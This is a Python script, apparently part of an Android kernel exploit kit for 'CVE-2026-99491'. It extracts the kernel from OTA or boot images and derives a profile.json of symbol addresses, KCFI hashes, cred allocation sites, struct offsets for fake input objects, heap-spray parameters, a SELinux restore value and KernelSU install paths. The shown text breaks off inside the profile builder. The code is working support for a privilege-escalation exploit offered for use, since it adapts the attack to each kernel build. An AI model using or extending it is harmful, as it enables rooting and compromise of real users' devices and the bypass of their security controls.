#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Regenerate PicoBox payload/profile.json and payload/ko-syms.txt.

This is a single-file, Python-standard-library-only replacement for the
payload adaptation steps (payload_dumper + vmlinux-to-elf + adapt.py +
gen-ko-syms.py).  It reads the kernel directly from a full OTA zip, a
payload.bin, a boot.img, or a raw arm64 Image, extracts the embedded
kallsyms/BTF/config, and derives every per-build value in profile.json.

Usage:
    python tools/gen-payload.py \
        --input 6.3.3-202612171804-RELEASE-user-swan-...zip \
        --lkm lkm-aarch64-android16-6.12_kernelsu.ko \
        --out-dir payload

Only the stock OTA / boot image and the KernelSU LKM are needed; no ADB,
no pip packages, no external binaries.  Tested with CPython 3.9+.

Inputs:
    full OTA zip   payload.bin must be stored (not deflated) in the zip;
                   only the boot partition's operations are read.
    payload.bin    full payload (version 1 or 2).
    boot.img       Android boot image (header v0-v4).
    Image          raw arm64 Linux kernel Image.

Supported payload operations: REPLACE, REPLACE_BZ, REPLACE_XZ, ZERO,
DISCARD (the operations used by full OTAs).  Differential OTA payloads
(SOURCE_* / PUFFDIFF / BROTLI_BSDIFF / ...) are rejected.
"""

import argparse
import bz2
import hashlib
import json
import lzma
import os
import struct
import sys
import zipfile
import zlib
from pathlib import Path

CVE = "CVE-2026-99491"
LINK_BASE = 0xFFFFFFC080000000
VERIFIED_RELEASE = "6.12.58-android16-6-g142ddad31e60-abogki576095858-4k"

# ---------------------------------------------------------------------------
# Payload / boot image extraction
# ---------------------------------------------------------------------------

PB_REPLACE = 0
PB_REPLACE_BZ = 1
PB_ZERO = 6
PB_DISCARD = 7
PB_REPLACE_XZ = 8

PB_TYPE_NAMES = {
    0: "REPLACE", 1: "REPLACE_BZ", 2: "MOVE", 3: "BSDIFF",
    4: "SOURCE_COPY", 5: "SOURCE_BSDIFF", 6: "ZERO", 7: "DISCARD",
    8: "REPLACE_XZ", 9: "PUFFDIFF", 10: "BROTLI_BSDIFF",
    11: "ZUCCHINI", 12: "LZ4DIFF_BSDIFF", 13: "LZ4DIFF_PUFFDIFF",
}


class GenError(Exception):
    pass


def _pb_varint(buf, pos):
    result = 0
    shift = 0
    while True:
        if pos >= len(buf):
            raise GenError("truncated protobuf varint")
        b = buf[pos]
        pos += 1
        result |= (b & 0x7F) << shift
        if not (b & 0x80):
            return result, pos
        shift += 7
        if shift > 70:
            raise GenError("protobuf varint is too long")


def pb_fields(buf):
    """Decode one level of protobuf wire format into (field, wire, value)."""
    out = []
    pos = 0
    end = len(buf)
    while pos < end:
        key, pos = _pb_varint(buf, pos)
        field = key >> 3
        wire = key & 7
        if wire == 0:
            val, pos = _pb_varint(buf, pos)
        elif wire == 1:
            if pos + 8 > end:
                raise GenError("truncated protobuf fixed64")
            val = buf[pos:pos + 8]
            pos += 8
        elif wire == 2:
            length, pos = _pb_varint(buf, pos)
            if pos + length > end:
                raise GenError("truncated protobuf bytes field")
            val = buf[pos:pos + length]
            pos += length
        elif wire == 5:
            if pos + 4 > end:
                raise GenError("truncated protobuf fixed32")
            val = buf[pos:pos + 4]
            pos += 4
        else:
            raise GenError("unsupported protobuf wire type %d" % wire)
        out.append((field, wire, val))
    return out


def _pb_submessage(buf, field_no, required=False):
    vals = [v for f, w, v in pb_fields(buf) if f == field_no and w == 2]
    if not vals:
        if required:
            raise GenError("protobuf is missing field %d" % field_no)
        return b""
    return vals[0]


def _parse_extents(buf):
    start = 0
    count = 0
    for field, wire, val in pb_fields(buf):
        if field == 1 and wire == 0:
            start = val
        elif field == 2 and wire == 0:
            count = val
    return start, count


def _parse_install_op(buf):
    op = {
        "type": 0, "data_offset": 0, "data_length": 0,
        "dst_extents": [], "data_hash": b"",
    }
    for field, wire, val in pb_fields(buf):
        if wire == 0 and field == 1:
            op["type"] = val
        elif wire == 0 and field == 2:
            op["data_offset"] = val
        elif wire == 0 and field == 3:
            op["data_length"] = val
        elif wire == 2 and field == 6:
            op["dst_extents"].append(_parse_extents(val))
        elif wire == 2 and field == 8:
            op["data_hash"] = val
    return op


def _extract_partition_from_payload(f, payload_base, payload_size, partition):
    f.seek(payload_base)
    head = f.read(20)
    if len(head) != 20:
        raise GenError("payload.bin is too short")
    magic, version, manifest_size = struct.unpack(">4sQQ", head)
    if magic != b"CrAU":
        raise GenError("not an Android OTA payload (bad magic)")
    if version not in (1, 2):
        raise GenError("unsupported payload version %d" % version)
    sig_size = 0
    if version >= 2:
        raw = f.read(4)
        if len(raw) != 4:
            raise GenError("truncated payload header")
        sig_size = struct.unpack(">I", raw)[0]
    header_size = 20 + (4 if version >= 2 else 0)
    manifest = f.read(manifest_size)
    if len(manifest) != manifest_size:
        raise GenError("truncated payload manifest")
    data_start = header_size + manifest_size + sig_size
    if data_start >= payload_size:
        raise GenError("payload data starts past end of payload")
    f.seek(payload_base + data_start)

    block_size = 4096
    partitions = []
    for field, wire, val in pb_fields(manifest):
        if field == 3 and wire == 0:
            block_size = val
        elif field == 13 and wire == 2:
            partitions.append(val)
    if block_size <= 0 or block_size % 512:
        raise GenError("invalid payload block size %d" % block_size)

    wanted = None
    for part in partitions:
        name = ""
        for field, wire, val in pb_fields(part):
            if field == 1 and wire == 2:
                name = val.decode("utf-8", "replace")
                break
        if name == partition:
            wanted = part
            break
    if wanted is None:
        names = []
        for part in partitions:
            for field, wire, val in pb_fields(part):
                if field == 1 and wire == 2:
                    names.append(val.decode("utf-8", "replace"))
                    break
        raise GenError("partition %r not in payload (have: %s)" %
                       (partition, ", ".join(names[:20]) + ("..." if len(names) > 20 else "")))

    total_size = 0
    expected_hash = b""
    ops = []
    for field, wire, val in pb_fields(wanted):
        if field == 7 and wire == 2:
            for pf, pw, pv in pb_fields(val):
                if pf == 1 and pw == 0:
                    total_size = pv
                elif pf == 2 and pw == 2:
                    expected_hash = pv
        elif field == 8 and wire == 2:
            ops.append(_parse_install_op(val))
    if total_size <= 0:
        raise GenError("partition %r has no size in manifest" % partition)

    out = bytearray(total_size)
    for index, op in enumerate(ops):
        op_type = op["type"]
        if op_type not in (PB_REPLACE, PB_REPLACE_BZ, PB_REPLACE_XZ,
                           PB_ZERO, PB_DISCARD):
            raise GenError(
                "partition %r operation #%d is %s: differential/unsupported "
                "OTA payloads are not supported (use a full OTA zip)" %
                (partition, index, PB_TYPE_NAMES.get(op_type, str(op_type))))
        raw = b""
        if op_type in (PB_REPLACE, PB_REPLACE_BZ, PB_REPLACE_XZ):
            f.seek(payload_base + data_start + op["data_offset"])
            raw = f.read(op["data_length"])
            if len(raw) != op["data_length"]:
                raise GenError("truncated data for operation #%d" % index)
            if op["data_hash"] and \
                    hashlib.sha256(raw).digest() != op["data_hash"]:
                raise GenError("operation #%d data SHA-256 mismatch" % index)
            if op_type == PB_REPLACE:
                data = raw
            elif op_type == PB_REPLACE_BZ:
                try:
                    data = bz2.decompress(raw)
                except OSError as exc:
                    raise GenError("operation #%d: bad bz2 data: %s" % (index, exc))
            else:
                try:
                    data = lzma.decompress(raw)
                except lzma.LZMAError as exc:
                    raise GenError("operation #%d: bad xz data: %s" % (index, exc))
        else:
            data = b""

        extents = op["dst_extents"]
        if not extents:
            if op_type == PB_DISCARD:
                continue
            raise GenError("operation #%d has no destination extents" % index)
        want_len = sum(n * block_size for _, n in extents)
        if op_type in (PB_ZERO, PB_DISCARD):
            for start, nblocks in extents:
                start_off = start * block_size
                end_off = start_off + nblocks * block_size
                if end_off > total_size:
                    raise GenError("operation #%d extent is out of bounds" % index)
                if op_type == PB_ZERO:
                    out[start_off:end_off] = b"\x00" * (nblocks * block_size)
            continue

        if len(data) != want_len:
            raise GenError(
                "operation #%d decompressed to %d bytes, expected %d" %
                (index, len(data), want_len))
        cursor = 0
        for start, nblocks in extents:
            n = nblocks * block_size
            start_off = start * block_size
            if start_off + n > total_size:
                raise GenError("operation #%d extent is out of bounds" % index)
            out[start_off:start_off + n] = data[cursor:cursor + n]
            cursor += n

    digest = hashlib.sha256(out).hexdigest()
    if expected_hash and digest != expected_hash.hex():
        raise GenError("partition %r SHA-256 mismatch: got %s, manifest says %s" %
                       (partition, digest, expected_hash.hex()))
    return bytes(out)


def _kernel_from_boot_image(boot):
    if len(boot) < 44 or boot[:8] != b"ANDROID!":
        raise GenError("not an Android boot image (bad magic)")
    kernel_size = struct.unpack_from("<I", boot, 8)[0]
    header_version = struct.unpack_from("<I", boot, 40)[0]
    if header_version >= 3:
        page_size = 4096
    else:
        page_size = struct.unpack_from("<I", boot, 36)[0]
        if page_size <= 0 or page_size & (page_size - 1) or page_size > 0x10000:
            raise GenError("invalid boot image page size %d" % page_size)
    kernel = boot[page_size:page_size + kernel_size]
    if len(kernel) != kernel_size:
        raise GenError("boot image kernel is truncated")
    _check_arm64_image(kernel)
    return kernel


def _check_arm64_image(image):
    if len(image) < 64 or image[0x38:0x3C] != b"ARMd":
        raise GenError("not a raw arm64 Linux kernel Image (missing ARM64 magic)")
    if len(image) < 0x1000:
        raise GenError("kernel Image is too short")


def _kernel_from_ota_zip(path, partition="boot"):
    with zipfile.ZipFile(path) as zf:
        info = None
        for entry in zf.infolist():
            if entry.filename == "payload.bin" or entry.filename.endswith("/payload.bin"):
                info = entry
                break
        if info is None:
            raise GenError("no payload.bin inside %s" % path)
        if info.compress_type != zipfile.ZIP_STORED:
            raise GenError(
                "payload.bin is compressed inside the zip; extract it first and "
                "pass payload.bin as --input")
        with open(path, "rb") as raw:
            raw.seek(info.header_offset)
            local = raw.read(30)
            if len(local) != 30 or local[:4] != b"PK\x03\x04":
                raise GenError("bad local header for payload.bin")
            name_len, extra_len = struct.unpack_from("<HH", local, 26)
            base = info.header_offset + 30 + name_len + extra_len
            boot = _extract_partition_from_payload(raw, base, info.file_size,
                                                   partition)
    return _kernel_from_boot_image(boot)


def load_kernel(path, partition="boot"):
    path = Path(path)
    with open(path, "rb") as f:
        head = f.read(8)
        if head[:4] == b"PK\x03\x04":
            f.close()
            return _kernel_from_ota_zip(path, partition), "OTA zip"
        if head[:4] == b"CrAU":
            size = os.fstat(f.fileno()).st_size
            boot = _extract_partition_from_payload(f, 0, size, partition)
            return _kernel_from_boot_image(boot), "payload.bin"
        if head == b"ANDROID!":
            f.seek(0)
            return _kernel_from_boot_image(f.read()), "boot.img"
        f.seek(0)
        image = f.read()
    _check_arm64_image(image)
    return image, "raw Image"


# ---------------------------------------------------------------------------
# kallsyms recovery (Linux >= 6.4 arm64, CONFIG_KALLSYMS_BASE_RELATIVE)
# ---------------------------------------------------------------------------

def _align(value, alignment):
    return (value + alignment - 1) & ~(alignment - 1)


def _locate_token_table(image):
    """Return (token_table_offset, token_table_end, token_index_offset, tokens)."""
    digits = b"".join(bytes((c, 0)) for c in b"0123456789")
    hits = []
    pos = 0
    while True:
        pos = image.find(digits, pos)
        if pos < 0:
            break
        hits.append(pos)
        pos += 1

    results = []
    for hit in hits:
        # hit points at the start of token 48 ('0'); walk back 48 tokens.
        p = hit
        ok = True
        for _ in range(ord("0")):
            if p <= 0 or image[p - 1] != 0:
                ok = False
                break
            end = p - 1
            start = end
            while start > 0 and image[start - 1] != 0 and end - start < 60:
                start -= 1
            if end - start >= 60:
                ok = False
                break
            p = start
        if not ok:
            continue
        table_start = p
        tokens = []
        q = table_start
        for _ in range(256):
            e = image.find(b"\x00", q, q + 60)
            if e < 0:
                ok = False
                break
            tok = image[q:e]
            if any(b < 0x20 or b > 0x7E for b in tok):
                ok = False
                break
            tokens.append(tok)
            q = e + 1
        if not ok or tokens[48:58] != [bytes((c,)) for c in b"0123456789"]:
            continue
        offsets = []
        cur = 0
        for tok in tokens:
            offsets.append(cur)
            cur += len(tok) + 1
        index_bytes = struct.pack("<256H", *offsets)
        ti = image.find(index_bytes, q, q + 512 + 64)
        if ti < 0:
            continue
        results.append((table_start, q, ti, tokens))
    if len(results) != 1:
        raise GenError("could not uniquely locate kallsyms token table "
                       "(%d candidates)" % len(results))
    return results[0]


def _find_markers(image, token_table):
    """Locate the u32 kallsyms_markers array right before the token table."""
    for pad in range(0, 8):
        end = token_table - pad
        if end % 4:
            continue
        limit = max(0, end - 0x40000)
        m = end - 4
        while m >= limit:
            if image[m:m + 4] == b"\x00\x00\x00\x00":
                count = (end - m) // 4
                if 8 <= count <= 16384:
                    vals = struct.unpack_from("<%dI" % count, image, m)
                    if vals[0] == 0 and all(
                            0x100 <= vals[i] - vals[i - 1] <= 0x40000
                            for i in range(1, count)):
                        return m, end, vals
            m -= 4
    raise GenError("could not locate kallsyms_markers")


def _skip_names(image, pos, count):
    end = len(image)
    for _ in range(count):
        if pos >= end:
            return -1
        b = image[pos]
        pos += 1
        if b & 0x80:
            if pos >= end:
                return -1
            b = (b & 0x7F) | (image[pos] << 7)
            pos += 1
        if b == 0 or b > 1024:
            return -1
        pos += b
        if pos > end:
            return -1
    return pos


def _find_names(image, markers_offset, markers):
    """Find kallsyms_names start using the markers table."""
    end = markers_offset
    hi = end - markers[-1]
    lo = max(0, hi - 0x4000)
    lo = (lo // 4) * 4
    for start in range(lo, hi + 1, 4):
        if _skip_names(image, start, 256) != start + markers[1]:
            continue
        # Parse the complete names stream and check every 256-symbol marker.
        p = start
        count = 0
        ok = True
        n_markers = len(markers)
        for k in range(n_markers - 1):
            if p != start + markers[k]:
                ok = False
                break
            p = _skip_names(image, p, 256)
            if p < 0:
                ok = False
                break
            count += 256
        if not ok or p != start + markers[-1]:
            continue
        # Final (possibly partial) 256-symbol chunk, allowing zero padding
        # between the end of kallsyms_names and kallsyms_markers.
        while p < end:
            if image[p] == 0 and all(b == 0 for b in image[p:end]):
                break
            length = image[p]
            q = p + 1
            if length & 0x80:
                if q >= end:
                    ok = False
                    break
                length = (length & 0x7F) | (image[q] << 7)
                q += 1
            if length == 0 or q + length > end:
                ok = False
                break
            p = q + length
            count += 1
        if not ok or end - p > 16:
            continue
        # kallsyms_num_syms sits just before kallsyms_names as a u32/u64.
        count_ok = False
        for delta in range(4, min(40, start) + 1, 4):
            off = start - delta
            if delta >= 8 and struct.unpack_from("<Q", image, off)[0] == count:
                count_ok = True
                break
            if struct.unpack_from("<I", image, off)[0] == count:
                count_ok = True
                break
        if count_ok:
            return start, count
    raise GenError("could not locate kallsyms_names")


def parse_kallsyms(image):
    """Return (symbols_by_name, sorted_addresses, info dict)."""
    table_start, table_end, token_index, tokens = _locate_token_table(image)
    markers_offset, markers_end, markers = _find_markers(image, table_start)
    names_start, num_syms = _find_names(image, markers_offset, markers)

    # Kallsyms offsets table follows token_index since Linux 6.4.
    offsets_start = _align(token_index + 512, 8)
    raw_offsets = struct.unpack_from("<%di" % num_syms, image, offsets_start)
    rel_pos = _align(offsets_start + 4 * num_syms, 8)
    if rel_pos + 8 > len(image):
        raise GenError("kallsyms offsets table runs past end of image")
    relative_base = struct.unpack_from("<Q", image, rel_pos)[0]
    if relative_base < 0xFFFF000000000000:
        raise GenError("kallsyms relative_base at 0x%x is not a kernel address; "
                       "CONFIG_KALLSYMS_BASE_RELATIVE appears to be disabled" %
                       rel_pos)
    negative = sum(1 for o in raw_offsets if o < 0)
    absolute_percpu = negative * 2 >= num_syms
    if absolute_percpu:
        addresses = [(relative_base - 1 - o) if o < 0 else o for o in raw_offsets]
    else:
        addresses = [relative_base + o for o in raw_offsets]

    raw_names = []
    p = names_start
    for _ in range(num_syms):
        length = image[p]
        p += 1
        if length & 0x80:
            length = (length & 0x7F) | (image[p] << 7)
            p += 1
        encoded = image[p:p + length]
        p += length
        raw_names.append(b"".join(tokens[b] for b in encoded))

    symbols = {}
    for addr, raw in zip(addresses, raw_names):
        if not raw:
            continue
        name = raw[1:].decode("latin1")
        if name and addr:
            symbols.setdefault(name, addr)
    sorted_addresses = sorted(a for a in addresses if a)
    info = {
        "num_syms": num_syms,
        "relative_base": relative_base,
        "absolute_percpu": absolute_percpu,
        "names": names_start,
        "markers": markers_offset,
        "token_table": table_start,
        "offsets": offsets_start,
    }
    return symbols, sorted_addresses, info


# ---------------------------------------------------------------------------
# BTF / config / release extraction
# ---------------------------------------------------------------------------

class BTF:
    def __init__(self, data):
        if len(data) < 24:
            raise GenError("BTF blob is too short")
        magic, version, flags, hdr_len, type_off, type_len, str_off, str_len = \
            struct.unpack_from("<HBBIIIII", data, 0)
        if magic != 0xEB9F or version != 1 or hdr_len < 24:
            raise GenError("bad BTF header")
        if type_off + type_len > len(data) - hdr_len or \
                str_off + str_len > len(data) - hdr_len:
            raise GenError("BTF sections are out of bounds")
        self.type_data = data[hdr_len + type_off:hdr_len + type_off + type_len]
        self.str_data = data[hdr_len + str_off:hdr_len + str_off + str_len]
        self.raw = data
        self.types = self._parse_types()

    def string(self, off):
        if off >= len(self.str_data):
            return ""
        end = self.str_data.find(b"\x00", off)
        if end < 0:
            end = len(self.str_data)
        return self.str_data[off:end].decode("utf-8", "replace")

    def _parse_types(self):
        types = []
        pos = 0
        data = self.type_data
        while pos < len(data):
            if pos + 12 > len(data):
                raise GenError("truncated BTF type at offset %d" % pos)
            name_off, info, size_or_type = struct.unpack_from("<III", data, pos)
            kind = (info >> 24) & 0x1F
            vlen = info & 0xFFFF
            kflag = (info >> 31) & 1
            pos += 12
            extra = 0
            if kind == 1:          # INT
                extra = 4
            elif kind == 3:        # ARRAY
                extra = 12
            elif kind in (4, 5):   # STRUCT, UNION
                extra = vlen * 12
            elif kind == 6:        # ENUM
                extra = vlen * 8
            elif kind == 13:       # FUNC_PROTO
                extra = vlen * 8
            elif kind == 14:       # VAR
                extra = 4
            elif kind == 15:       # DATASEC
                extra = vlen * 12
            elif kind == 17:       # DECL_TAG
                extra = 4
            elif kind == 19:       # ENUM64
                extra = vlen * 12
            if pos + extra > len(data):
                raise GenError("truncated BTF type payload at offset %d" % pos)
            members = []
            if kind in (4, 5):
                for i in range(vlen):
                    m_name, m_type, m_off = struct.unpack_from(
                        "<III", data, pos + i * 12)
                    members.append((m_name, m_type, m_off, kflag))
            types.append({
                "name": self.string(name_off),
                "kind": kind,
                "vlen": vlen,
                "size": size_or_type,
                "members": members,
            })
            pos += extra
        return types

    def _struct(self, name):
        for t in self.types:
            if t["kind"] in (4, 5) and t["name"] == name:
                return t
        return None

    def struct_offsets(self, name):
        t = self._struct(name)
        if t is None:
            return None
        out = {}
        for m_name, _m_type, m_off, kflag in t["members"]:
            bit_off = (m_off & 0xFFFFFF) if kflag else m_off
            out[self.string(m_name)] = bit_off // 8
        return out

    def struct_size(self, name):
        t = self._struct(name)
        return None if t is None else t["size"]


def extract_btf(image):
    pat = b"\x9f\xeb\x01\x00"
    pos = 0
    candidates = []
    while True:
        pos = image.find(pat, pos)
        if pos < 0:
            break
        start = pos
        pos += 1
        if start + 24 > len(image):
            continue
        magic, version, flags, hdr_len, type_off, type_len, str_off, str_len = \
            struct.unpack_from("<HBBIIIII", image, start)
        if magic != 0xEB9F or version != 1 or flags != 0 or hdr_len != 24:
            continue
        if type_off != 0 or str_off != type_len:
            continue
        total = hdr_len + str_off + str_len
        if total < 1024 or start + total > len(image):
            continue
        candidates.append((start, image[start:start + total]))
    for start, data in candidates:
        try:
            btf = BTF(data)
        except GenError:
            continue
        if btf._struct("input_dev") is not None and \
                btf._struct("uhid_device") is not None and \
                btf._struct("cred") is not None:
            return btf, start
    raise GenError("embedded BTF not found in kernel Image")


def extract_config(image):
    start = image.find(b"IKCFG_ST")
    if start < 0:
        raise GenError("embedded kernel config (IKCFG_ST) not found")
    end = image.find(b"IKCFG_ED", start + 8)
    if end < 0:
        raise GenError("embedded kernel config (IKCFG_ED) not found")
    blob = image[start + 8:end]
    try:
        cfg = zlib.decompress(blob, 16 + zlib.MAX_WBITS)
    except zlib.error as exc:
        raise GenError("cannot decompress embedded kernel config: %s" % exc)
    return cfg.decode("utf-8", "replace")


def find_release(image):
    marker = b"Linux version "
    pos = image.find(marker)
    if pos < 0:
        pos = image.find(b"Linux version ", 0x1000)
    if pos < 0:
        raise GenError("kernel release banner not found in Image")
    chunk = image[pos + len(marker):pos + len(marker) + 160]
    release = chunk.split(b" ", 1)[0].decode("ascii", "replace")
    if not release:
        raise GenError("empty kernel release banner")
    return release


def mem_alloc_mode(config_text):
    lines = [line.strip() for line in config_text.splitlines()]
    if "CONFIG_MEM_ALLOC_PROFILING=y" not in lines:
        return "off"
    if "CONFIG_MEM_ALLOC_PROFILING_ENABLED_BY_DEFAULT=y" in lines:
        return "tagged"
    return "untagged"


# ---------------------------------------------------------------------------
# arm64 BL instruction decoding (cred allocation call site)
# ---------------------------------------------------------------------------

def find_bl_calls(image, image_base, start_addr, end_addr, target_addr):
    """Return return addresses of BL instructions in [start, end) targeting target."""
    calls = []
    begin = start_addr - image_base
    end = min(end_addr, start_addr + 0x4000) - image_base
    if begin < 0 or end > len(image):
        raise GenError("function bytes are outside the kernel Image")
    for off in range(begin & ~3, end - 3, 4):
        word = struct.unpack_from("<I", image, off)[0]
        if (word & 0xFC000000) != 0x94000000:      # BL #imm26
            continue
        imm = word & 0x03FFFFFF
        if imm & 0x02000000:
            imm -= 0x04000000
        pc = image_base + off
        if pc + (imm << 2) == target_addr:
            calls.append(pc + 4)
    return calls


# ---------------------------------------------------------------------------
# Profile
# ---------------------------------------------------------------------------

ADDRESS_SYMBOLS = [
    ("sym_uhid_worker", "uhid_device_add_worker"),
    ("sym_ihe_default", "input_handle_events_default"),
    ("sym_inject_event", "input_inject_event"),
    ("sym_selinux_state", "selinux_state"),
    ("sym_init_cred", "init_cred"),
    ("sym_per_cpu_offset", "__per_cpu_offset"),
    ("sym_runqueues", "runqueues"),
    ("sym_input_dev_list", "input_dev_list"),
]

# Known-good layout for the swan 6.12 kernel.  Values are still derived from
# the image; differences are reported as warnings.
REF_OFFSETS = {
    "uhid_device": {
        "head": 4492, "outq": 4496, "worker": 9216,
    },
    "input_dev": {
        "id": 24, "evbit": 40, "absbit": 152, "absinfo": 328, "swbit": 200,
        "event": 480, "grab": 488, "event_lock": 496, "h_list": 1472,
        "node": 1488, "num_vals": 1504, "max_vals": 1508, "vals": 1512,
        "inhibited": 1552,
    },
    "input_handle": {"dev": 24, "handler": 32, "handle_events": 40},
    "input_handler": {"event": 8},
    "selinux_state": {"enforcing": 0, "initialized": 1},
    "cred": {
        "uid": 8, "euid": 24, "securebits": 40, "cap_permitted": 56,
        "cap_effective": 64, "cap_bset": 72, "security": 128, "user": 136,
        "user_ns": 144,
    },
    "wait_queue_head": {"head": 8},
    "rq": {"curr": 3344, "idle": 3360},
    "task_struct": {"real_cred": 2296, "cred": 2304, "comm": 2320},
    "work_struct": {"func": 24},
}

REF_SIZES = {
    "uhid_device": 9248, "input_dev": 1592, "input_handle": 88,
    "input_handler": 128, "cred": 184, "wait_queue_head": 24,
    "input_absinfo": 24,
}

REF_KCFI = {
    "input_handle_events_default": 0xB87C5CCB,
    "input_inject_event": 0x76675260,
}

FAKE_LAYOUT = [
    ("input_handle", 512, 640),
    ("input_handler", 640, 800),
    ("input_dev", 800, 2400),
]

# Fixed design constants of the exploit (not derived from the kernel).
PROFILE_TAIL_INTS = [
    ("c_off_h", 512),
    ("c_off_p", 640),
    ("c_off_d", 800),
    ("c_off_e", 2400),
    ("c_off_scratch", 2560),
    ("c_off_fake", 3000),
]

PROFILE_SPRAY_INTS = [
    ("selinux_restore_value", 0x00000100),
    ("spray_pairs", 24),
    ("spray_len", 1664),
    ("spray_count", 4096),
    ("spray_spread_ms", 300),
    ("spray_burst_min", 512),
    ("spray_burst_step", 64),
    ("spray_wait_ms", 0),
    ("spray_hold_wait_ms", 10000),
    ("spray_fill", 64),
    ("spray_trigger_rounds", 4),
    ("spray_respray_rounds", 3),
    ("spray_cpu", 0),
    ("spray_skb_req", 2048),
]

PROFILE_PM_STRINGS = [
    ("pm_binder_lib", "libbinder_ndk.so"),
    ("pm_service", "package"),
    ("pm_interface", "android.content.pm.IPackageManager"),
]

PROFILE_PM_INTS = [
    ("pm_txn_get_application_info", 9),
    ("pm_txn_get_package_info", 3),
    ("pm_user_id", 0),
]

PROFILE_STRINGS = [
    ("ksu_manager", "me.weishu.kernelsu"),
    ("ksu_manager_apk_root", "/data/app"),
    ("selinux_shell_domain", "u:r:shell:s0"),
    ("ksu_workdir", "/data/local/tmp/cve99491"),
    ("ksu_module_name", "kernelsu.ko"),
    ("ksu_ksud_name", "ksud"),
    ("ksu_ksud_path", "/data/adb/ksud"),
    ("ksu_ksu_bin_dir", "/data/adb/ksu/bin"),
    ("ksu_modules_dir", "/data/adb/modules"),
    ("ksu_lib_subpath", "lib/arm64/libksud.so"),
    ("ksu_lib_subpath_v8a", "lib/arm64-v8a/libksud.so"),
]


def _warn(warnings, message):
    warnings.append(message)


def build_profile(image, btf, config_text, symbols, sorted_addresses,
                  release, label, warnings):
    if not symbols:
        raise GenError("no kernel symbols recovered")

    base = symbols.get("_text", LINK_BASE)
    if base != LINK_BASE:
        _warn(warnings, "kernel link base _text is 0x%x (expected 0x%x)" %
              (base, LINK_BASE))

    def need_sym(name):
        addr = symbols.get(name)
        if not addr:
            raise GenError("required kernel symbol %r is missing from kallsyms" % name)
        return addr

    def read_u32(vaddr, what):
        off = vaddr - base
        if off < 0 or off + 4 > len(image):
            raise GenError("%s at 0x%x is outside the kernel Image" % (what, vaddr))
        return struct.unpack_from("<I", image, off)[0]

    profile = {
        "format": 1,
        "cve": CVE,
        "release": release,
        "arch": "arm64",
        "label": label,
        "verified": 0,
        "page_size": 4096,
    }

    for key, sym_name in ADDRESS_SYMBOLS:
        addr = symbols.get(sym_name)
        if not addr:
            if sym_name == "input_handle_events_default":
                for legacy in ("input_handle_event", "input_inject_event"):
                    if symbols.get(legacy):
                        addr = symbols[legacy]
                        _warn(warnings, "input_handle_events_default missing; "
                              "using %s for the legacy handler path" % legacy)
                        break
            if not addr:
                raise GenError("required kernel symbol %r is missing from kallsyms" %
                               sym_name)
        profile[key] = "0x%016x" % addr

    for name in ("input_handle_events_default", "input_inject_event"):
        addr = symbols.get(name)
        if not addr:
            raise GenError("required kernel symbol %r is missing from kallsyms" % name)
        got = read_u32(addr - 4, "KCFI type hash before %s" % name)
        if got != REF_KCFI[name]:
            _warn(warnings, "KCFI hash for %s is 0x%08x (reference 0x%08x)" %
                  (name, got, REF_KCFI[name]))
        if name == "input_handle_events_default":
            kcfi_handle_events = got
        else:
            kcfi_handler_event = got

    # --- cred allocation site in prepare_creds ---
    mode = mem_alloc_mode(config_text)
    prep = need_sym("prepare_creds")
    kmem = need_sym("kmem_cache_alloc_noprof")
    nxt = next((a for a in sorted_addresses if a > prep), prep + 0x4000)
    calls = find_bl_calls(image, base, prep, nxt, kmem)
    if not calls:
        raise GenError("no BL kmem_cache_alloc_noprof call found in prepare_creds")
    if mode == "tagged":
        if len(calls) < 2:
            raise GenError("config has tagged MEM_ALLOC_PROFILING but "
                           "prepare_creds has only one allocation call")
        site = calls[1]
    else:
        site = calls[0]
    cred_site_low21 = site & 0x1FFFFF

    # --- BTF layout ---
    offsets = {}
    sizes = {}
    for struct_name in REF_SIZES:
        offs = btf.struct_offsets(struct_name)
        if offs is None:
            raise GenError("required BTF struct %r is missing" % struct_name)
        offsets[struct_name] = offs
        size = btf.struct_size(struct_name)
        if size is None or size <= 0:
            raise GenError("required BTF struct %r has no size" % struct_name)
        sizes[struct_name] = size
        if size != REF_SIZES[struct_name]:
            _warn(warnings, "sizeof(%s) = %d (reference %d)" %
                  (struct_name, size, REF_SIZES[struct_name]))
    for struct_name, ref_members in REF_OFFSETS.items():
        offs = offsets.get(struct_name)
        if offs is None:
            offs = btf.struct_offsets(struct_name)
            if offs is None:
                raise GenError("required BTF struct %r is missing" % struct_name)
            offsets[struct_name] = offs
        for member, ref_value in ref_members.items():
            if member not in offs:
                raise GenError("required BTF member %s.%s is missing" %
                               (struct_name, member))
            if offs[member] != ref_value:
                _warn(warnings, "offsetof(%s, %s) = %d (reference %d)" %
                      (struct_name, member, offs[member], ref_value))

    for struct_name, start, limit in FAKE_LAYOUT:
        end = start + sizes[struct_name]
        if end > limit:
            raise GenError("struct %s (%d bytes) does not fit the fake layout "
                           "window %d..%d" % (struct_name, sizes[struct_name],
                                              start, limit))

    def offs(struct_name, member):
        try:
            return offsets[struct_name][member]
        except KeyError:
            raise GenError("required BTF member %s.%s is missing" %
                           (struct_name, member))

    # uhid_device layout (waitq and input_buf are dynamic, not in the ref table)
    if "waitq" not in offsets["uhid_device"]:
        raise GenError("uhid_device.waitq is missing from BTF")
    if "input_buf" not in offsets["uhid_device"]:
        raise GenError("uhid_device.input_buf is missing from BTF")
    uhid_waitq_self = offsets["uhid_device"]["waitq"] + offs("wait_queue_head", "head")
    uhid_input_buf_data_off = offsets["uhid_device"]["input_buf"] + 6
    if uhid_input_buf_data_off != 86:
        _warn(warnings, "uhid_input_buf_data_off = %d (reference 86)" %
              uhid_input_buf_data_off)
    uhid_worker_func_off = offs("uhid_device", "worker") + offs("work_struct", "func")
    uhid_serial_read_base_off = uhid_input_buf_data_off + 2

    cred_rcu_off = offsets["cred"].get("")
    if cred_rcu_off is None or sizes["cred"] <= cred_rcu_off:
        raise GenError("anonymous struct cred.rcu member is missing from BTF")
    cred_rcu_size = sizes["cred"] - cred_rcu_off

    cap_last_cap = read_u32(need_sym("cap_last_cap"), "cap_last_cap")
    cap_full_mask = (1 << (cap_last_cap + 1)) - 1

    cred_size = sizes["cred"]
    profile["cred_site_low21"] = cred_site_low21
    profile["cred_req"] = cred_size
    profile["cred_bytes"] = cred_size
    profile["uhid_waitq_self"] = uhid_waitq_self
    profile["kcfi_handle_events"] = kcfi_handle_events
    profile["kcfi_handler_event"] = kcfi_handler_event
    profile["rq_off_curr"] = offs("rq", "curr")
    profile["rq_off_idle"] = offs("rq", "idle")
    profile["ts_off_cred"] = offs("task_struct", "cred")
